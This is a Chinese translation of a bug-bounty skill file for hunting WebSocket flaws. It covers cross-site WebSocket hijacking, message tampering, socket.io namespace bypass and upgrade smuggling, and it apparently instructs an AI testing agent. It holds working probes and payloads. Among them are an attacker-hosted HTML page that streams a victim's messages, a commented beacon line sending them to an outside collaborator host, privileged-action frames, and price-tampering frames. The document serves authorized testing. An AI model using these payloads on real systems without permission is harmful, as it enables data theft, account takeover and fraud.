---
name: hunt-websocket
description: "Hunt WebSocket vulnerabilities — Cross-Site WebSocket Hijacking (CSWSH), missing/weak Origin validation on the WS handshake, no per-message authentication, message tampering, socket.io namespace/room authorization bypass, and handshake-layer Upgrade smuggling. Use when target has WebSocket endpoints (ws:// or wss://), socket.io / SignalR / Phoenix Channels, real-time features, chat, live dashboards, notifications, or trading platforms."
sources: hackerone_public, portswigger_research, cve
report_count: 8
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-websocket/SKILL.md](../../../../skills/hunt-websocket/SKILL.md)

# HUNT-WEBSOCKET —— WebSocket 安全

## 皇冠明珠目标

CSWSH（Cross-Site WebSocket Hijacking，跨站 WebSocket 劫持）配合 cookie 认证的握手
且没有 CSRF/每连接令牌 = High–Critical（实时外泄任意已登录受害者的数据）。

**价值最高的利用链：**

- **CSWSH → 数据外泄 / ATO** —— 握手依赖环境 cookie 认证、没有 CSRF 令牌、不强制 Origin → 攻击者页面以受害者身份打开 WS 并持续流出其消息/PII/令牌。如果流中携带会话/刷新/CSRF 令牌，则升级为 ATO。
- **无每消息认证** —— 有 HTTP/握手认证，但单个 WS 帧不再重新鉴权 → 特权消息被接受（`deleteUser`、`getSecretConfig`）。
- **消息篡改** —— 修改传输中的帧（价格、数量、userId、金额）用于交易/游戏/结账应用 → 金融欺诈。
- **socket.io 命名空间 / 房间鉴权绕过** —— 在没有权限检查的情况下连接到特权命名空间或加入其他用户的房间 → 跨租户实时外泄。
- **握手层 Upgrade 走私** —— 畸形的 `Upgrade`/`Connection`/`Sec-WebSocket-*` 握手使前端代理和源站对是否发生升级产生分歧 → 请求走私隧道。

---

## 依据 —— 参考案例（挖掘前阅读）

这些是公开、可核验的参考。用它们来校准一个*真正*的 WS 发现项长什么样，以及它是如何被证明的。不要编造额外的报告 ID 或赏金金额。

| #   | 来源 / ID                                                                              | 类别      | 经验要点                                                                                                                   |
| --- | -------------------------------------------------------------------------------------- | --------- | -------------------------------------------------------------------------------------------------------------------------- |
| 1   | PortSwigger Web Security Academy —— “Cross-site WebSocket hijacking”（研究 + 靶场）    | CSWSH     | 标准 CSWSH 模型：cookie 认证握手 + 无 CSRF 令牌 + 缺失 Origin 检查 → 攻击者以受害者身份读取/发送。权威方法论。             |
| 2   | Christian Schneider —— “Cross-Site WebSocket Hijacking (CSWSH)”（原始披露/文章，2013） | CSWSH     | 首个公开的 CSWSH 技术：cookie 认证握手 + 不强制 Origin；PoC 必须证明在攻击者浏览器中收到了受害者数据，而不仅仅是一个 101。 |
| 3   | 本仓库 hunt-csrf 集合中引用的 Coda CSWSH                                               | CSWSH     | 实时协作应用通常仅通过 cookie 认证 socket；Origin 白名单是缺失的控制措施。                                                 |
| 4   | CVE-2020-7662 —— `websocket-extensions`（Node）ReDoS                                   | DoS       | 精心构造的 `Sec-WebSocket-Extensions` 头会触发灾难性回溯 —— 握手头也是攻击面，不只是帧。                                   |
| 5   | CVE-2024-37890 —— `ws`（Node）DoS                                                      | DoS       | 大量握手请求头即可耗尽服务器；证实握手本身在任何帧出现之前就可被解析器攻击。                                               |
| 6   | 过时的 `socket.io` / Engine.IO 技术栈                                                  | socket.io | 这就引出了 Phase 7 的版本指纹识别步骤 —— 先指纹识别版本，再检查该发行版的已知公告。                                        |

> 上面只有四个 CVE 给出了确切 ID，因为它们可核验。对于你无法确定确切标识符的任何情况，描述该技术时**不要**引用 —— 错误的 CVE 比没有更糟。

---

## Phase 1 —— 发现 WebSocket 端点

```bash
# Grep JS for WS connections (handshake URLs, socket.io clients)
grep -rE "new WebSocket|io\(|io\.connect|socket\.io|new SockJS|signalr|Phoenix\.Socket|wss?://" \
  recon/$TARGET/ --include="*.js" 2>/dev/null | \
  grep -oE "(wss?://[^'\"]+|/[a-zA-Z0-9/_.-]*socket[^'\"]*|/signalr[^'\"]*|/cable\b)" | sort -u

# Crawl URLs for realtime hints
grep -iE "socket|/ws\b|websocket|stream|realtime|live|chat|events|/cable|/signalr|notifications" \
  recon/$TARGET/urls.txt | sort -u

# Probe handshake (101 = upgrade supported)
curl -sI -o /dev/null -w "%{http_code}\n" \
  -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" \
  -H "Sec-WebSocket-Key: $(head -c16 /dev/urandom | base64)" \
  "https://$TARGET/ws"

# socket.io polling handshake leaks version + sid
curl -s "https://$TARGET/socket.io/?EIO=4&transport=polling" | head -c 300; echo

# Non-standard WS ports
nmap -sV -p 80,443,3000,3001,8080,8443,8888,9000 $TARGET 2>/dev/null | grep open
```

在 Burp Pro 中，浏览应用之后使用 `get_proxy_websocket_history`（以及 WebSockets 标签页）来枚举活动 socket、消息结构以及哪些帧携带认证敏感数据。

---

## Phase 2 —— CSWSH（Cross-Site WebSocket Hijacking，跨站 WebSocket 劫持）

CSWSH 需要同时满足三个条件：(a) 握手通过**环境凭证**认证（自动发送 cookie），(b) 握手**没有不可预测的每连接令牌**（没有 CSRF 令牌 / URL 或 body 中没有令牌），以及 (c) 服务器**不强制 Origin**。缺少任何一条攻击就不成立。

```bash
# Step 1 — Confirm handshake auth model in DevTools → Network → WS → Headers.
#   Look for: Cookie: session=...  AND  the ABSENCE of any per-request token
#   (no ?token=, no Sec-WebSocket-Protocol carrying a bearer, no body nonce).
#   If a unique token rides the handshake, CSWSH is NOT exploitable cross-site.

# Step 2 — Probe Origin enforcement (this is a SIGNAL, not a confirmation)
wscat -c "wss://$TARGET/ws" \
  --header "Origin: https://evil.com" \
  --header "Cookie: session=YOUR_SESSION"
# A 101 from a foreign Origin only proves the handshake opened.
# It does NOT confirm CSWSH — the server may still validate Origin at the
# message layer, refuse to stream authenticated data, or require a token
# in the first app-level frame. Treat 101 as "candidate", move to Step 3.
```

```html
<!-- Step 3 — Real PoC: host on attacker origin, open while a SEPARATE victim
     account is logged into TARGET in the same browser. The bug is only
     confirmed if attacker JS RECEIVES the victim's data (or successfully
     sends a privileged frame). Cross-origin JS cannot set Origin/Cookie —
     the browser does, which is exactly the threat model. -->
<html><body><pre id="out"></pre><script>
var marker = "CSWSH-" + Math.random().toString(36).slice(2);   // unique per run
var ws = new WebSocket("wss://TARGET/ws");                     // attacker cannot forge Origin
ws.onopen = () => {
  log("[+] 101 opened from attacker origin");
  ws.send(JSON.stringify({type:"subscribe", channel:"user_notifications", _m:marker}));
};
ws.onmessage = e => {
  log("VICTIM-DATA: " + e.data);
  // Exfil PROOF to your Collaborator/listener so receipt is logged out-of-band:
  // navigator.sendBeacon("https://<collab-id>.oastify.com/cswsh?d=" + encodeURIComponent(e.data));
};
ws.onerror = e => log("ERR (likely Origin/auth rejected at message layer)");
function log(s){document.getElementById("out").textContent += s + "\n";}
</script></body></html>
```

**假阳性排除项：**

- 从 `Origin: evil.com` 收到一个完整的 `101` **不是**发现项。许多服务器接受升级，然后什么也不发送，或者在第一个已认证帧时就关闭。
- 验证你收到的数据属于与攻击者**不同的账户**，使用唯一标记 / 你植入账户 B 的独特受害者 PII。
- 把收到的 payload 外泄到 **Burp Collaborator / 一个 OAST 监听器**，以便带外记录收取 —— 这就是你在报告中的影响证据。
- 如果握手携带每连接令牌（在 URL、子协议或第一帧中），CSWSH**不能**跨站利用；降级或放弃。

---

## Phase 3 —— WS 消息缺失 / 弱认证

握手认证 ≠ 每消息认证。应用常常只认证 socket 一次，之后便信任每一帧。

```bash
# No cookie at all — does the server process app frames?
wscat -c "wss://$TARGET/ws"
# > {"type":"getUserData","userId":1}
# > {"type":"getAdminPanel"}

# Low-priv session sending high-priv actions
wscat -c "wss://$TARGET/ws" --header "Cookie: session=LOW_PRIV_SESSION"
# > {"action":"deleteUser","userId":999}
# > {"action":"getSecretConfig"}
```

**验证：** 特权操作必须产生真实效果（删除一个测试用户、返回机密配置、通过第二通道可见的状态变更）—— 一个*被接受但被静默忽略*的帧不是发现项。以未认证客户端身份重新运行，确认该操作不是仅仅无害地广播给了所有人。

### 已签名消息的重放

如果消息带有签名（例如 `{"type":"payment","amount":100,"signature":"..."}`），测试重放的时效性和会话绑定。捕获一条已签名消息并测试：(a) **时间窗口绕过**：在其过期时间戳之后重放该消息（时钟偏差/校验缺口），(b) **会话绕过**：从用户 A 的会话捕获已签名消息并在用户 B 的会话中重放 —— 如果被接受，说明签名没有绑定到用户/会话 ID。使用 Burp Repeater 存储并重放已签名帧，或在时间窗口过去后在 `wscat` 中重构同一条消息。

### 业务逻辑滥用：状态机绕过与速率限制规避

有状态协议（例如一个交易平台期望 `connect → authenticate → verify_balance → place_order`）可能接受乱序消息或跳过前置步骤。测试：(a) **状态跳过**：连接后立即发送 `place_order`，而不先 `authenticate` 或 `verify_balance` —— 如果缺少逐消息校验，许多技术栈不会强制严格顺序，(b) **高频刷屏**：快速发送相同或大量消息以绕过 WS 层速率限制（与 HTTP 速率限制不同）—— 测试每秒数百条消息，看服务器是限流、返回 429 还是关闭连接。如果它接受并处理全部，就可能滥用业务逻辑（例如用多笔小额支付绕过金额上限，或通过快速订阅耗尽资源）。

---

## Phase 4 —— 消息篡改（金融 / 游戏 / 结账）

```bash
# Intercept + edit in Burp (Proxy → WebSockets history → right-click → Send to
# Repeater, or edit-and-forward). Try server-trusted client values:
#   {"price":100}      -> {"price":0.01}
#   {"amount":1}       -> {"amount":9999}
#   {"userId":123}     -> {"userId":1}        # impersonate admin
#   {"orderTotal":...} -> recompute downstream?

# wscat replay of a tampered frame
wscat -c "wss://$TARGET/trade" --header "Cookie: session=SESSION"
# > {"action":"buy","amount":1,"price":0.01}
```

**验证：** 被篡改的值必须在服务端持久存在 —— 通过 REST/订单 API 或一个全新的 socket 确认订单/余额/价格确实反映了这次篡改。许多 UI 会乐观地把你的帧回显回来；那个回显**不是**证据。展示金融/状态影响，最好是在沙箱/测试工具上。

---

## Phase 5 —— socket.io / SignalR / Phoenix 命名空间与房间鉴权绕过

Engine.IO/socket.io 是叠加在原始 WebSocket 之上的协议。包前缀（Engine.IO `4`=MESSAGE 包裹 socket.io `0`=CONNECT、`1`=DISCONNECT、`2`=EVENT）携带命名空间/房间意图。加入时应当检查授权；但常常并没有。

```bash
# 1) Open the raw socket.io WebSocket (Engine.IO v4)
wscat -c "wss://$TARGET/socket.io/?EIO=4&transport=websocket" \
  --header "Cookie: session=YOUR_SESSION"

# 2) Respond to the server's Engine.IO OPEN ('0{...}') so the connection lives,
#    then CONNECT to a namespace with a socket.io CONNECT packet.
#    CORRECT packet to join the /admin namespace:  40/admin,
#       4 = Engine.IO MESSAGE,  0 = socket.io CONNECT,  /admin, = namespace
#    (NOT a ?nsp= query param — see Phase 7. NOT 42 — 42 is MESSAGE+EVENT.)
# > 40/admin,
#    Server replies 40/admin,{"sid":"..."} on success, or 44/admin,{...} (error)
#    on rejection. A 40 success to a privileged namespace as a low/no-priv
#    user is the bug.

# 3) Once in a namespace, emit an EVENT (42) to join another user's room:
# > 42/admin,["join",{"room":"user_999_private"}]
# > 42["subscribe",{"channel":"admin_events"}]      # root namespace
#    Watch for 42 EVENT frames carrying ANOTHER user's data.
```

**验证：** 区分*已连接命名空间*与*已收到特权数据*。只有当收到包含其他租户/用户数据的 `42` 事件帧，或特权 emit 产生可核验的服务端效果时，才能确认发现项。一个 `40/admin` 确认之后没有任何后续数据，可能只是一个已打开但空的命名空间。

> SignalR 类似：在 `/<hub>/negotiate` 协商，然后连接并 `Invoke`/`Send` hub 方法 —— 测试方法级授权。Phoenix Channels：`phx_join` 到 `topic:subtopic`，检查服务器的 `join/3` 是否对该 topic 做授权。

---

## Phase 6 —— 握手层 Upgrade 走私（不是帧走私）

重要：一旦 WebSocket 建立，你的 payload 会被包裹在 WS 帧中，**永远不会**被代理重新按 HTTP 解析。在打开的 `wscat` 会话中输入 `GET /admin HTTP/1.1` 毫无作用。WebSocket 相关的走私存在于**握手层**，在任何帧出现之前。

真正的技术：发送一个 **前端代理** 和 **源站** 解读不同的 WebSocket Upgrade 请求 —— 例如一个错误的 `Sec-WebSocket-Version` 让源站回复 `426 Upgrade Required`（或 `400`），而代理已经判定该连接“已升级”并停止解析 HTTP。于是代理把后续字节当作不透明流直接隧道传给源站，让你绕过前端控制（WAF/鉴权）走私任意 HTTP 请求。

```bash
# Detection is HTTP-layer, not frame-layer. Use Burp Repeater / send_http1_request
# and toggle ONE handshake variable at a time, comparing front-vs-origin behavior:

#  A) Valid-looking upgrade but unsupported version:
#     Upgrade: websocket
#     Connection: Upgrade
#     Sec-WebSocket-Version: 777          <- origin should 426; does the proxy still tunnel?
#     Sec-WebSocket-Key: <16-byte base64>

#  B) Upgrade header present but Connection: keep-alive (mismatch)
#  C) Smuggled second request body after a "successful" 101, then send a normal
#     follow-up request on the same connection and watch for a desynced response.
```

用 Burp Pro 的 **HTTP Request Smuggler** 扩展来驱动它（它内置 WebSocket-upgrade 测试用例），而不是手工操作。**验证**方式与经典走私完全一样：通过时序/差分探测证明失同步，**并且**展示真实影响（到达内部/禁止路径、缓存投毒、或捕获另一个用户的请求）—— 必须对照 **Burp Collaborator / OAST** 确认，绝不要凭单个模糊响应下结论。

---

## Phase 7 —— socket.io / Engine.IO 细节

```bash
# Version + initial sid (handshake JSON after the leading Engine.IO digit)
curl -s "https://$TARGET/socket.io/?EIO=4&transport=polling" | head -c 300; echo
# Old/EOL socket.io stacks have known issues — fingerprint the version, then check that release's advisories;
# fingerprint the client lib version from JS bundles too.

# Namespace selection is a PROTOCOL message, not a URL param.
#   WRONG:  wscat -c "wss://$TARGET/socket.io/?EIO=4&transport=websocket&nsp=/admin"
#           ^ `nsp` is NOT a recognized socket.io query param. It is silently
#             ignored and you connect to the ROOT namespace "/". You will believe
#             you tested /admin when you did not.
#   RIGHT:  open the socket, then send the CONNECT packet  40/admin,  (Phase 5).

# Forged/replayed sid against the polling transport (session fixation / hijack probe)
curl -s "https://$TARGET/socket.io/?EIO=4&transport=polling&sid=FAKE_OR_VICTIM_SID"
#   400 "Session ID unknown" = good. A 200 that resumes another sid's stream = bug.
```

---

## 工具

```bash
npm install -g wscat                 # CLI WS client (raw + socket.io)
brew install websocat                # alt client; supports text/binary + autoreconnect
# Burp Suite Pro: WebSockets history (intercept/edit/replay), HTTP Request
#   Smuggler extension (handshake-upgrade smuggling), Collaborator for OAST proof.
# Burp MCP: get_proxy_websocket_history / get_proxy_websocket_history_regex to
#   enumerate frames; generate_collaborator_payload + get_collaborator_interactions
#   to prove out-of-band receipt from a CSWSH/smuggling PoC.
```

---

## 利用链表

| WS 发现项             | 关联到                              | 影响                                  |
| --------------------- | ----------------------------------- | ------------------------------------- |
| CSWSH + 流中含令牌    | 从受害者帧窃取会话/刷新/CSRF 令牌   | ATO（Critical）                       |
| CSWSH 已确认          | 订阅受害者频道，外泄到 OAST         | 实时数据窃取（High）                  |
| 无每消息认证          | 发送管理员/特权帧                   | 权限提升（Critical）                  |
| 消息篡改              | 修改价格/金额/userId，在服务端确认  | 金融欺诈（Critical）                  |
| 命名空间/房间鉴权绕过 | 加入其他租户的房间，读取 `42` 事件  | 跨租户外泄（High）                    |
| 握手 Upgrade 走私     | 绕过 WAF/鉴权隧道 HTTP，OAST 已确认 | 走私 → SSRF/缓存投毒（High–Critical） |

---

## 验证（报告前强制）

- ✅ **CSWSH：** 攻击者源的 PoC HTML，在另一个*不同*的受害者账户已登录的情况下打开，必须**收到该受害者的数据**（通过唯一植入标记 / 独特 PII 验证）并将其外泄到 **Collaborator/OAST**。从外部源收到一个裸 `101` 不是发现项。
- ✅ **无每消息认证：** 特权帧产生**可核验的服务端效果**（通过第二通道 / REST API 确认状态变更），而不仅仅是“被接受”。
- ✅ **消息篡改：** 被篡改的值**在服务端持久存在**（通过订单/余额 API 确认），而不只是回显在 UI 中。
- ✅ **命名空间/房间绕过：** 收到包含另一用户数据的 **`42` 事件帧**，而不只是一个 `40` 命名空间确认。
- ✅ **Upgrade 走私：** 通过时序/差分探测证明失同步**并且**有真实影响，**OAST 已确认**。不要凭单个响应猜测。
- ❌ 拒绝：仅一个 101、被接受但被忽略的帧、自己回显的消息、已连接但空的命名空间，或任何缺少带外/跨账户证明的“已确认”声明。

**严重性：**

- CSWSH 泄露会话/刷新令牌 → ATO：**Critical**
- CSWSH → 实时会话数据窃取：**High**
- 管理员/特权 WS 操作无认证：**Critical**
- 金融消息篡改（服务端已确认）：**Critical**
- 命名空间/房间订阅绕过（跨租户）：**High**
